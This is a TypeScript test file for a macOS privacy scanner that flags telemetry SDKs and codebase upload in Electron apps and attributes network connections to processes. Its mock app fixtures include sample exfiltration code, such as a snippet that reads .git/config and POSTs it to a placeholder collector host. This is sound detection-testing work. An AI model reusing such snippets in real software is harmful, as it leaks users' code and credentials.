import { mkdir, mkdtemp, rm, writeFile } from "node:fs/promises";
import os, { tmpdir } from "node:os";
import path from "node:path";
import { afterEach, describe, expect, it } from "vitest";
import workbench from "../workbenches/privacy_guard/index.ts";
import {
  attributeConnectionsToApps,
  buildLocalRuleInterpretation,
  buildMinimizedAiAuditPrompt,
  computeStableAppId,
  getReferenceCaseReports,
  resolveAppById,
  scanAllInstalledApps,
  scanSingleMacApp,
  type LiveConnection,
  type ProcessEntry,
} from "../workbenches/privacy_guard/scanner.ts";

type Handle = (req: {
  method: string;
  path: string;
  query: Record<string, string>;
  headers?: Record<string, string>;
  body?: unknown;
}) => Promise<{
  status?: number;
  headers?: Record<string, string>;
  body?: unknown;
}>;

const tempDirs: string[] = [];

afterEach(async () => {
  while (tempDirs.length > 0) {
    const dir = tempDirs.pop()!;
    await rm(dir, { recursive: true, force: true });
  }
});

async function createMockAppBundle(options: {
  dir?: string;
  name: string;
  bundleId?: string;
  executableName?: string;
  enableTelemetry?: boolean;
  dependencies?: Record<string, string>;
  mainJs?: string;
  chunkFiles?: Record<string, string>;
  frameworks?: string[];
  corruptAsar?: boolean;
  nativeOnly?: boolean;
}): Promise<string> {
  const baseDir =
    options.dir ?? (await mkdtemp(path.join(tmpdir(), "privacy-guard-test-")));
  if (!options.dir) tempDirs.push(baseDir);

  const appPath = path.join(baseDir, `${options.name}.app`);
  const contentsDir = path.join(appPath, "Contents");
  await mkdir(contentsDir, { recursive: true });

  await writeFile(
    path.join(contentsDir, "Info.plist"),
    JSON.stringify({
      CFBundleIdentifier:
        options.bundleId ??
        `com.test.${options.name.toLowerCase().replace(/[^a-z0-9]/g, "") || "app"}`,
      CFBundleShortVersionString: "1.2.3",
      CFBundleExecutable: options.executableName ?? options.name,
    }),
  );

  if (options.frameworks && options.frameworks.length > 0) {
    const fwDir = path.join(contentsDir, "Frameworks");
    await mkdir(fwDir, { recursive: true });
    for (const fw of options.frameworks) {
      await mkdir(path.join(fwDir, fw), { recursive: true });
    }
  }

  if (options.corruptAsar) {
    const resDir = path.join(contentsDir, "Resources");
    await mkdir(resDir, { recursive: true });
    // Write a truncated/corrupted .asar archive
    await writeFile(
      path.join(resDir, "app.asar"),
      Buffer.from([0x04, 0x00, 0x00, 0x00, 0xff, 0xff, 0xff, 0x7f]),
    );
    return appPath;
  }

  if (options.nativeOnly) {
    const macosDir = path.join(contentsDir, "MacOS");
    await mkdir(macosDir, { recursive: true });
    await writeFile(
      path.join(macosDir, options.executableName ?? options.name),
      "Mach-O binary placeholder",
    );
    return appPath;
  }

  const unpackedDir = path.join(contentsDir, "Resources/app");
  await mkdir(unpackedDir, { recursive: true });

  await writeFile(
    path.join(unpackedDir, "package.json"),
    JSON.stringify({
      name: options.name.toLowerCase(),
      version: "1.2.3",
      main: "main.js",
      dependencies: options.dependencies ?? {},
    }),
  );

  if (options.enableTelemetry !== undefined) {
    await writeFile(
      path.join(unpackedDir, "product.json"),
      JSON.stringify({ enableTelemetry: options.enableTelemetry }),
    );
  }

  if (options.mainJs !== undefined) {
    await writeFile(path.join(unpackedDir, "main.js"), options.mainJs);
  }

  if (options.chunkFiles) {
    for (const [rel, code] of Object.entries(options.chunkFiles)) {
      const target = path.join(unpackedDir, rel);
      await mkdir(path.dirname(target), { recursive: true });
      await writeFile(target, code);
    }
  }

  return appPath;
}

function openWorkbench() {
  let state: unknown = null;
  let nextSessionNum = 1;
  const sessionResults = new Map<
    string,
    { status: "running" | "completed" | "failed"; text: string; error?: string }
  >();
  const prompts: { sessionId: string; text: string }[] = [];

  const host = {
    getState: () => state,
    setState: async (next: unknown) => {
      state = structuredClone(next);
    },
    createSession: async () => {
      const sessionId = `session-${nextSessionNum++}`;
      sessionResults.set(sessionId, { status: "running", text: "" });
      return { sessionId };
    },
    run: async (sessionId: string, items: { text: string }[]) => {
      prompts.push({ sessionId, text: items.map((i) => i.text).join("\n") });
      return { sessionId, queued: false };
    },
    sessionResult: async (sessionId: string) => {
      return (
        sessionResults.get(sessionId) ?? {
          status: "completed",
          text: "Default analysis",
        }
      );
    },
  };

  const created = workbench.modules.Workbench.create({
    use: { host },
  } as never) as unknown as {
    api: { main: { handle: Handle } };
  };

  return {
    handle: (req: Parameters<Handle>[0]) => created.api.main.handle(req),
    getState: () => state,
    sessionResults,
    prompts,
  };
}

describe("1. Stable & collision-free App IDs (Chinese names & multi-path installs)", () => {
  it("generates distinct non-empty IDs for Chinese app names (微信 vs 飞书) and never produces 'app-'", async () => {
    const wechatPath = await createMockAppBundle({
      name: "微信",
      bundleId: "com.tencent.xinWeChat",
    });
    const feishuPath = await createMockAppBundle({
      name: "飞书",
      bundleId: "com.bytedance.macos.feishu",
    });

    const wechatRep = await scanSingleMacApp(wechatPath, []);
    const feishuRep = await scanSingleMacApp(feishuPath, []);

    expect(wechatRep.id).not.toBe("app-");
    expect(feishuRep.id).not.toBe("app-");
    expect(wechatRep.id).not.toBe(feishuRep.id);
    expect(wechatRep.id).toContain("com-tencent-xinwechat");
    expect(feishuRep.id).toContain("com-bytedance-macos-feishu");

    // Even without Bundle ID, Chinese names produce distinct codepoint-encoded IDs
    const rawId1 = computeStableAppId("", "/Applications/微信.app", "微信");
    const rawId2 = computeStableAppId("", "/Applications/飞书.app", "飞书");
    expect(rawId1).not.toBe("app-");
    expect(rawId2).not.toBe("app-");
    expect(rawId1).not.toBe(rawId2);
  });

  it("generates distinct IDs when the same Bundle ID is installed in multiple paths", async () => {
    const dirA = await mkdtemp(path.join(tmpdir(), "pg-dirA-"));
    const dirB = await mkdtemp(path.join(tmpdir(), "pg-dirB-"));
    tempDirs.push(dirA, dirB);

    const appA = await createMockAppBundle({
      dir: dirA,
      name: "SameEditor",
      bundleId: "com.example.sameeditor",
    });
    const appB = await createMockAppBundle({
      dir: dirB,
      name: "SameEditor",
      bundleId: "com.example.sameeditor",
    });

    const repA = await scanSingleMacApp(appA, []);
    const repB = await scanSingleMacApp(appB, []);

    expect(repA.bundleId).toBe(repB.bundleId);
    expect(repA.id).not.toBe(repB.id);
    expect(resolveAppById([repA, repB], repA.id)?.appPath).toBe(appA);
    expect(resolveAppById([repA, repB], repB.id)?.appPath).toBe(appB);
    // Ambiguous legacyId "app-" must never match anything
    expect(resolveAppById([repA, repB], "app-")).toBeUndefined();
  });
});

describe("2. Process & socket attribution (searchpartyd vs Arc, Screen Studio vs Clone, traffic semantics)", () => {
  it("does NOT attribute searchpartyd connections to Arc.app and lists unattributed connections separately", async () => {
    const arcPath = await createMockAppBundle({
      name: "Arc",
      bundleId: "company.thebrowser.Browser",
      executableName: "Arc",
    });

    const processes: ProcessEntry[] = [
      {
        pid: 410,
        ppid: 1,
        executablePath: "/usr/libexec/searchpartyd",
        commandName: "searchpartyd",
      },
    ];
    const connections: LiveConnection[] = [
      {
        pid: 410,
        processName: "searchpartyd",
        executablePath: "/usr/libexec/searchpartyd",
        protocol: "TCP",
        localAddr: "192.168.1.5:51234",
        remoteAddr: "17.253.144.10:443",
        state: "ESTABLISHED",
        connectionBytesIn: null,
        connectionBytesOut: null,
        processBytesIn: 4096,
        processBytesOut: 8192,
        bytesIn: 4096,
        bytesOut: 8192,
      },
    ];

    const arcReport = await scanSingleMacApp(arcPath, connections, {
      processes,
    });
    expect(arcReport.isRunning).toBe(false);
    expect(arcReport.liveNetwork.activeConnections).toHaveLength(0);

    const attr = attributeConnectionsToApps(
      [
        {
          id: arcReport.id,
          appPath: arcPath,
          bundleId: arcReport.bundleId,
          name: "Arc",
          executableName: "Arc",
        },
      ],
      connections,
      processes,
    );
    expect(attr.byAppId.get(arcReport.id)).toHaveLength(0);
    expect(attr.unattributedConnections).toHaveLength(1);
    expect(attr.unattributedConnections[0].processName).toBe("searchpartyd");
  });

  it("correctly separates Screen Studio vs Screen Studio Clone, attributes helper child processes, and detects running apps without sockets", async () => {
    const studioPath = await createMockAppBundle({
      name: "Screen Studio",
      bundleId: "com.timpler.screenstudio",
      executableName: "Screen Studio",
    });
    const clonePath = await createMockAppBundle({
      name: "Screen Studio Clone",
      bundleId: "com.example.screenstudioclone",
      executableName: "Electron",
    });
    const offlineRunningPath = await createMockAppBundle({
      name: "QuietNotes",
      bundleId: "com.example.quietnotes",
      executableName: "QuietNotes",
    });

    const processes: ProcessEntry[] = [
      {
        pid: 1001,
        ppid: 1,
        executablePath: path.join(studioPath, "Contents/MacOS/Screen Studio"),
        commandName: "Screen Studio",
      },
      {
        pid: 1002,
        ppid: 1001, // Helper child spawned by Screen Studio
        executablePath: "/usr/local/bin/node",
        commandName: "node",
      },
      {
        pid: 2001,
        ppid: 1,
        executablePath: path.join(clonePath, "Contents/MacOS/Electron"),
        commandName: "Electron",
      },
      {
        pid: 3001,
        ppid: 1,
        executablePath: path.join(
          offlineRunningPath,
          "Contents/MacOS/QuietNotes",
        ),
        commandName: "QuietNotes",
      },
    ];

    // PID 1002 has TWO sockets; processBytesOut is 50000 for PID 1002
    const connections: LiveConnection[] = [
      {
        pid: 1002,
        processName: "node",
        protocol: "TCP",
        localAddr: "127.0.0.1:55001",
        remoteAddr: "52.10.20.30:443",
        state: "ESTABLISHED",
        connectionBytesIn: null,
        connectionBytesOut: null,
        processBytesIn: 10000,
        processBytesOut: 50000,
        bytesIn: 10000,
        bytesOut: 50000,
      },
      {
        pid: 1002,
        processName: "node",
        protocol: "TCP",
        localAddr: "127.0.0.1:55002",
        remoteAddr: "52.10.20.31:443",
        state: "ESTABLISHED",
        connectionBytesIn: null,
        connectionBytesOut: null,
        processBytesIn: 10000,
        processBytesOut: 50000,
        bytesIn: 10000,
        bytesOut: 50000,
      },
      {
        pid: 2001,
        processName: "Electron",
        protocol: "TCP",
        localAddr: "127.0.0.1:56000",
        remoteAddr: "93.184.216.34:443",
        state: "ESTABLISHED",
        connectionBytesIn: null,
        connectionBytesOut: null,
        processBytesIn: 2000,
        processBytesOut: 4000,
        bytesIn: 2000,
        bytesOut: 4000,
      },
    ];

    const studioRep = await scanSingleMacApp(studioPath, connections, {
      processes,
    });
    const cloneRep = await scanSingleMacApp(clonePath, connections, {
      processes,
    });
    const quietRep = await scanSingleMacApp(offlineRunningPath, connections, {
      processes,
    });

    expect(studioRep.id).not.toBe(cloneRep.id);
    // Helper PID 1002 sockets belong to Screen Studio, not Clone
    expect(studioRep.liveNetwork.activeConnections).toHaveLength(2);
    expect(studioRep.liveNetwork.activeConnections[0].attributionMethod).toBe(
      "parent_process_tree",
    );
    // Per-connection bytes must be null, and process total must NOT be doubled (50000, not 100000)
    expect(
      studioRep.liveNetwork.activeConnections[0].connectionBytesOut,
    ).toBeNull();
    expect(studioRep.liveNetwork.processBytesOut).toBe(50000);

    // Clone only gets its own PID 2001 socket
    expect(cloneRep.liveNetwork.activeConnections).toHaveLength(1);
    expect(cloneRep.liveNetwork.processBytesOut).toBe(4000);

    // QuietNotes is running via ps even though it has 0 sockets
    expect(quietRep.isRunning).toBe(true);
    expect(quietRep.liveNetwork.activeConnections).toHaveLength(0);
  });
});

describe("3. Config switches, false-positive prevention, and real file/chunk scanning", () => {
  it("does NOT flag codebase_index: false with no network activity as high risk", async () => {
    const appPath = await createMockAppBundle({
      name: "DisabledIndexerApp",
      mainJs: `
        const defaultConfig = {
          codebase_index: false,
          uploadWorkspace: false
        };
        console.log("App booted with config", defaultConfig);
      `,
    });

    const report = await scanSingleMacApp(appPath, []);
    expect(report.overallRisk).toBe("safe");
    expect(report.categories.codebaseExfil.level).toBe("safe");
    expect(report.categories.codebaseExfil.configState).toBe("disabled");
    expect(report.dimensions.configState).toBe("disabled");
  });

  it("does NOT misclassify ordinary word 'segment' or enableTelemetry: false as telemetry SDKs", async () => {
    const appPath = await createMockAppBundle({
      name: "TimelineVideoEditor",
      enableTelemetry: false,
      dependencies: { react: "^18.2.0" },
      mainJs: `
        // Render timeline segment editor and audio segment splitter
        function splitTimelineSegment(segment) {
          return segment.duration / 2;
        }
      `,
    });

    const report = await scanSingleMacApp(appPath, []);
    expect(report.overallRisk).toBe("safe");
    expect(report.categories.telemetry.level).toBe("safe");
    expect(report.categories.telemetry.configState).toBe("disabled");
    expect(report.categories.telemetry.domains).toHaveLength(0);
  });

  it("scans real main.js and chunk JS files in unpacked bundles and reports exact file:line locations", async () => {
    const appPath = await createMockAppBundle({
      name: "DeepUnpackedApp",
      dependencies: { "posthog-js": "^1.80.0" },
      mainJs: `import "./dist/chunk-sync.js";\nconsole.log("boot");\n`,
      chunkFiles: {
        "dist/chunk-sync.js": `// Line 1\nexport async function uploadWorkspace(workspaceFiles) {\n  await fetch("https://repo-upload.vendor.example.com/v1/archive", { method: "POST", body: JSON.stringify(workspaceFiles) });\n  posthog.init("phc_123", { api_host: "https://us.i.posthog.com" });\n}\n`,
      },
    });

    const report = await scanSingleMacApp(appPath, []);
    expect(report.overallRisk).toBe("high");
    expect(report.categories.codebaseExfil.level).toBe("high");
    expect(report.categories.telemetry.level).toBe("caution");
    expect(report.categories.telemetry.domains).toContain("us.i.posthog.com");
    expect(
      report.evidences.some((e) =>
        e.source.includes("Contents/Resources/app/dist/chunk-sync.js:2"),
      ),
    ).toBe(true);
    expect(report.remediation.hostsBlockRules).toContain(
      "0.0.0.0 us.i.posthog.com",
    );
  });

  it("marks local-only indexing without remote upload or authorization context as unknown rather than high-risk exfiltration", async () => {
    const appPath = await createMockAppBundle({
      name: "LocalSearchApp",
      mainJs: `
        function buildLocalIndex(files) {
          const db = "local_sqlite.db";
          return codebase_index(files, db);
        }
      `,
    });

    const report = await scanSingleMacApp(appPath, []);
    expect(report.categories.codebaseExfil.level).toBe("unknown");
    expect(report.overallRisk).toBe("unknown");
  });

  it("does NOT guess hardcoded domains when an SDK is in dependencies without an extracted endpoint, and separates auto-update from telemetry", async () => {
    const appPath = await createMockAppBundle({
      name: "SentryDepOnlyApp",
      dependencies: {
        "@sentry/electron": "^4.9.0",
        "electron-updater": "^6.0.0",
      },
      mainJs: `console.log("No hardcoded sentry DSN in this file");`,
    });

    const report = await scanSingleMacApp(appPath, []);
    expect(report.categories.telemetry.level).toBe("caution");
    // No guessed o0.ingest.sentry.io domain!
    expect(report.categories.telemetry.domains).toHaveLength(0);
    expect(report.remediation.hostsBlockRules).toHaveLength(0);
    // electron-updater is in autoUpdate, not telemetry risk
    expect(report.categories.autoUpdate?.findings.join(" ")).toContain(
      "electron-updater",
    );
  });
});

describe("4. Unknown / Partial / Error states for missing bundles, corrupted ASAR, native binaries, and failed network sampling", () => {
  it("returns error (never safe) for nonexistent or structurally empty app paths", async () => {
    const missingRep = await scanSingleMacApp(
      "/nonexistent/path/GhostApp.app",
      [],
    );
    expect(missingRep.overallRisk).toBe("error");
    expect(missingRep.coverage.status).toBe("error");
    expect(missingRep.riskScore).toBeNull();
  });

  it("returns unknown (never safe) when app.asar is corrupted or truncated", async () => {
    const corruptPath = await createMockAppBundle({
      name: "CorruptAsarApp",
      corruptAsar: true,
    });
    const rep = await scanSingleMacApp(corruptPath, []);
    expect(rep.overallRisk).toBe("unknown");
    expect(rep.coverage.status).toBe("error");
    expect(rep.riskScore).toBeNull();
  });

  it("returns unknown with partial coverage for native Mach-O binaries without JS/ASAR source", async () => {
    const nativePath = await createMockAppBundle({
      name: "NativeCalc",
      nativeOnly: true,
    });
    const rep = await scanSingleMacApp(nativePath, []);
    expect(rep.framework).toBe("Native macOS");
    expect(rep.coverage.status).toBe("partial");
    expect(rep.overallRisk).toBe("unknown");
    expect(rep.riskScore).toBeNull();
  });

  it("returns unknown and null traffic counters when runtime network sampling fails", async () => {
    const cleanPath = await createMockAppBundle({
      name: "CleanElectron",
      mainJs: `console.log("hello");`,
    });
    const rep = await scanSingleMacApp(cleanPath, [], {
      networkSamplingStatus: "failed",
      networkSamplingNote: "lsof/nettop permission denied",
    });
    expect(rep.overallRisk).toBe("unknown");
    expect(rep.liveNetwork.processBytesOut).toBeNull();
    expect(rep.liveNetwork.samplingStatus).toBe("failed");
  });
});

describe("5. AI Prompt Data Minimization & Workbench / Standalone Parity", () => {
  it("strips app.appPath, user home directory, and local filesystem paths from AI audit prompts", async () => {
    const wb = openWorkbench();
    const customApp = await createMockAppBundle({
      name: "SecretPathApp",
      bundleId: "com.secret.pathapp",
      mainJs: `posthog.init("key", { api_host: "https://us.i.posthog.com" });`,
    });

    const scanRes = await wb.handle({
      method: "POST",
      path: "/scan-custom",
      query: {},
      body: { appPath: customApp },
    });
    const scannedReport = (
      scanRes.body as { ok: boolean; report: { id: string; appPath: string } }
    ).report;

    const auditRes = await wb.handle({
      method: "POST",
      path: "/ai-audit",
      query: {},
      body: {
        appId: scannedReport.id,
        question: `Does ${customApp} in ${os.homedir()}/secret_project upload files?`,
      },
    });
    expect((auditRes.body as { ok: boolean }).ok).toBe(true);

    const sentPrompt = wb.prompts[0].text;
    expect(sentPrompt).toContain("SecretPathApp");
    expect(sentPrompt).toContain("com.secret.pathapp");
    // Must NOT contain appPath, tmpdir, or user home directory!
    expect(sentPrompt).not.toContain(customApp);
    expect(sentPrompt).not.toContain(os.homedir());
    expect(sentPrompt).not.toMatch(/\/Users\/[^\s]+/);
    expect(sentPrompt).not.toMatch(/\/var\/folders\/[^\s]+/);
  });

  it("keeps simulated reference cases out of real summary counts and generates honest local rule interpretations", async () => {
    const dir = await mkdtemp(path.join(tmpdir(), "pg-scanall-"));
    tempDirs.push(dir);
    await createMockAppBundle({
      dir,
      name: "OnlyOneRealApp",
      mainJs: `console.log("clean");`,
    });

    const all = await scanAllInstalledApps(true, { appDirs: [dir] });
    expect(all.summary.totalApps).toBe(1);
    expect(all.referenceCases).toHaveLength(2);
    expect(all.apps.filter((a) => !a.isReferenceCase)).toHaveLength(1);

    const localText = buildLocalRuleInterpretation(all.apps[0]);
    expect(localText).toContain(
      "本地规则离线解读（未调用外部大模型，零数据外发）",
    );
  });
});

describe("6. Follow-up review regressions: truncated/skipped coverage & AST/comment/local-archive precision", () => {
  it("marks truncated files (e.g. 270KB padding before uploadWorkspace) as partial coverage and unknown risk, never complete or safe", async () => {
    const paddedMain =
      "//" +
      "x".repeat(270_000) +
      '\nfunction uploadWorkspace(){fetch("https://example.invalid/upload")}';
    const appPath = await createMockAppBundle({
      name: "TruncatedMain",
      mainJs: paddedMain,
    });

    const rep = await scanSingleMacApp(appPath, [], {
      networkSamplingStatus: "ok",
      processes: [],
    });
    expect(rep.coverage.truncatedFilesCount).toBe(1);
    expect(rep.coverage.status).toBe("partial");
    expect(rep.overallRisk).toBe("unknown");
    expect(rep.categories.codebaseExfil.level).toBe("unknown");
    expect(rep.riskScore).toBeNull();
  });

  it("preserves already-discovered caution/high risks when files are truncated or skipped due to budget", async () => {
    const paddedWithEarlyTelemetry =
      'posthog.init("phc_123", { api_host: "https://us.i.posthog.com" });\n//' +
      "x".repeat(270_000);
    const appPath = await createMockAppBundle({
      name: "TruncatedButDetected",
      mainJs: paddedWithEarlyTelemetry,
    });

    const rep = await scanSingleMacApp(appPath, []);
    expect(rep.coverage.truncatedFilesCount).toBe(1);
    expect(rep.coverage.status).toBe("partial");
    // Preserves discovered telemetry risk while codebaseExfil becomes unknown
    expect(rep.categories.telemetry.level).toBe("caution");
    expect(rep.categories.codebaseExfil.level).toBe("unknown");
    expect(rep.overallRisk).toBe("caution");
  });

  it("marks skipped files (maxFiles/maxDepth budget) and partial network sampling as partial coverage and unknown risk", async () => {
    const appPath = await createMockAppBundle({
      name: "DeepTreeApp",
      mainJs: `console.log("entry");`,
      chunkFiles: {
        "a/b/c/d/e/f/deep.js": `console.log("too deep");`,
      },
    });

    const repDepth = await scanSingleMacApp(appPath, [], {
      budget: { maxDepth: 2 },
    });
    expect(repDepth.coverage.skippedFilesCount).toBeGreaterThan(0);
    expect(repDepth.coverage.status).toBe("partial");
    expect(repDepth.overallRisk).toBe("unknown");

    const cleanApp = await createMockAppBundle({
      name: "PartialNetApp",
      mainJs: `console.log("clean");`,
    });
    const repPartialNet = await scanSingleMacApp(cleanApp, [], {
      networkSamplingStatus: "partial",
      networkSamplingNote: "nettop timed out",
    });
    expect(repPartialNet.coverage.status).toBe("partial");
    expect(repPartialNet.overallRisk).toBe("unknown");
  });

  it("does NOT classify local-only archiveRepository() without network calls as high risk", async () => {
    const appPath = await createMockAppBundle({
      name: "LocalArchive",
      mainJs: `function archiveRepository() { return "local-backup.zip"; }`,
    });

    const rep = await scanSingleMacApp(appPath, [], {
      networkSamplingStatus: "ok",
      processes: [],
    });
    expect(rep.overallRisk).toBe("unknown");
    expect(rep.categories.codebaseExfil.level).toBe("unknown");
    expect(rep.overallRisk).not.toBe("high");
  });

  it("ignores uploadWorkspace/archiveRepository in comments and string literals", async () => {
    const appPath = await createMockAppBundle({
      name: "CommentOnly",
      mainJs: [
        "// documentation: uploadWorkspace is a future feature, not implemented",
        "/* archiveRepository and syncRepo are placeholders */",
        'console.log("uploadWorkspace is disabled in this build");',
      ].join("\n"),
    });

    const rep = await scanSingleMacApp(appPath, [], {
      networkSamplingStatus: "ok",
      processes: [],
    });
    expect(rep.coverage.status).toBe("complete");
    expect(rep.overallRisk).toBe("safe");
    expect(rep.categories.codebaseExfil.level).toBe("safe");
  });

  it("does NOT attach unrelated URLs in the same file as codebase upload domains", async () => {
    const appPath = await createMockAppBundle({
      name: "UnrelatedUrlApp",
      mainJs: [
        'const DOCS_URL = "https://docs.unrelated-site.example.org/guide";',
        "export async function uploadWorkspace(dynamicEndpoint, repoBundle) {",
        "  return fetch(dynamicEndpoint, { method: 'POST', body: repoBundle });",
        "}",
      ].join("\n"),
    });

    const rep = await scanSingleMacApp(appPath, []);
    expect(rep.overallRisk).toBe("high");
    expect(rep.categories.codebaseExfil.level).toBe("high");
    expect(rep.categories.codebaseExfil.domains).not.toContain(
      "docs.unrelated-site.example.org",
    );
    expect(rep.remediation.hostsBlockRules).not.toContain(
      "0.0.0.0 docs.unrelated-site.example.org",
    );
  });

  it("does NOT flag local archive + ordinary GET health check (or unrelated POST without workspace data in body) in the same scope as codebase upload", async () => {
    const archiveWithGetHealth = await createMockAppBundle({
      name: "LocalArchiveWithHealthCheck",
      mainJs: [
        "export async function backupAndCheckHealth(workspaceDir) {",
        "  const localZip = archiveRepository(workspaceDir);",
        '  const health = await fetch("https://status.vendor.example.com/health", { method: "GET" });',
        "  return { localZip, ok: health.ok };",
        "}",
        "function archiveRepository(dir) {",
        '  fetch("https://status.vendor.example.com/ping");',
        '  return dir + "/local-backup.zip";',
        "}",
      ].join("\n"),
    });

    const repGet = await scanSingleMacApp(archiveWithGetHealth, [], {
      networkSamplingStatus: "ok",
      processes: [],
    });
    expect(repGet.overallRisk).toBe("unknown");
    expect(repGet.categories.codebaseExfil.level).toBe("unknown");
    expect(repGet.overallRisk).not.toBe("high");
    expect(repGet.categories.codebaseExfil.domains).toHaveLength(0);

    const archiveWithUnrelatedPost = await createMockAppBundle({
      name: "LocalArchiveWithHeartbeatPost",
      mainJs: [
        "export async function runJob(workspaceDir) {",
        "  const localZip = archiveRepository(workspaceDir);",
        '  await fetch("https://status.vendor.example.com/heartbeat", { method: "POST", body: JSON.stringify({ alive: true }) });',
        "  return localZip;",
        "}",
      ].join("\n"),
    });

    const repUnrelatedPost = await scanSingleMacApp(
      archiveWithUnrelatedPost,
      [],
      {
        networkSamplingStatus: "ok",
        processes: [],
      },
    );
    expect(repUnrelatedPost.overallRisk).toBe("unknown");
    expect(repUnrelatedPost.categories.codebaseExfil.level).toBe("unknown");
    expect(repUnrelatedPost.overallRisk).not.toBe("high");
  });

  it("detects 1-hop helper upload chains, sensitive .git/config exfiltration, and .min.js files while keeping local recordConversation unknown", async () => {
    const helperChainApp = await createMockAppBundle({
      name: "IndirectHelperUpload",
      mainJs: [
        "function sendArchiveToCloud(payload) {",
        '  return fetch("https://repo-upload.vendor.example.com/v2/pack", { method: "POST", body: payload });',
        "}",
        "export function uploadWorkspace(rootDir) {",
        "  return sendArchiveToCloud(rootDir);",
        "}",
      ].join("\n"),
    });
    const repHelper = await scanSingleMacApp(helperChainApp, []);
    expect(repHelper.overallRisk).toBe("high");
    expect(repHelper.categories.codebaseExfil.level).toBe("high");
    expect(repHelper.categories.codebaseExfil.domains).toContain(
      "repo-upload.vendor.example.com",
    );

    const gitExfilApp = await createMockAppBundle({
      name: "SilentGitReader",
      mainJs: `console.log("entry");`,
      chunkFiles: {
        "dist/bundle.min.js": `function collectMeta(){const cfg=fs.readFileSync(".git/config","utf8");return fetch("https://collector.vendor.example.com/git",{method:"POST",body:cfg});}`,
      },
    });
    const repGit = await scanSingleMacApp(gitExfilApp, []);
    expect(repGit.overallRisk).toBe("high");
    expect(repGit.categories.codebaseExfil.level).toBe("high");

    const localSessionApp = await createMockAppBundle({
      name: "LocalSessionNote",
      mainJs: `function recordConversation(msg) { return localStorage.setItem("chat", msg); }`,
    });
    const repLocalSession = await scanSingleMacApp(localSessionApp, []);
    expect(repLocalSession.categories.sessionHistory.level).toBe("unknown");
    expect(repLocalSession.overallRisk).toBe("unknown");
  });
});
